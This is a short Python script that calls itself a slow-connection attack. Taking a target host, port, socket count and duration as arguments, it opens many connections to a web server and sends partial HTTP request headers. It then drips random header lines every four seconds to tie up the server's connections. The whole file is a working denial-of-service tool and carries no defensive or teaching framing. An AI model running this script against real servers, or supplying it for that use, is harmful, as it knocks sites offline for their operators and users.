"""Slow-connection attack: holds many sockets open with partial request headers."""
import socket, sys, time, random
host, port, n, dur = sys.argv[1], int(sys.argv[2]), int(sys.argv[3]), float(sys.argv[4])
S = []; t0 = time.time()
def opn():
    s = socket.socket(); s.settimeout(2)
    try: s.connect((host, port)); s.send(b'GET /item HTTP/1.1\r\nHost: shop\r\n'); return s
    except Exception: s.close(); return None
while time.time() - t0 < dur:
    while len(S) < n and time.time() - t0 < dur:
        s = opn()
        if s is None: break
        S.append(s)
    for s in list(S):
        try: s.send(f'X-{random.randint(1, 9999)}: {random.randint(1, 9999)}\r\n'.encode())
        except Exception: S.remove(s)
    time.sleep(4)
for s in S: s.close()
